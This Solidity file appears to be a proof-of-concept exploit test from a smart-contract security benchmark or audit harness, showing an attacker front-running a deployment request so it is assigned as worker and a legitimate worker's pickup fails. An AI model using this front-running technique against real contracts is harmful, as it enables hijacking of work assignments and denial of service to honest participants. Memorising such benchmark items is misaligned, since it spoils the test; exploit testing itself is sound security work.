// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address worker2 = address(0xB0B1);
        address worker3 = address(0xB0B2);
        _attacker(attacker);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");

        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, "proposalA", "serverA");
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "serverB");

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, reqA
        );
        vm.prank(worker2);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "baseline pickup failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, attacker, "attacker not assigned as worker");

        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, reqB
        );
        vm.prank(worker3);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "fresh worker pickup unexpectedly succeeded");
    }
}
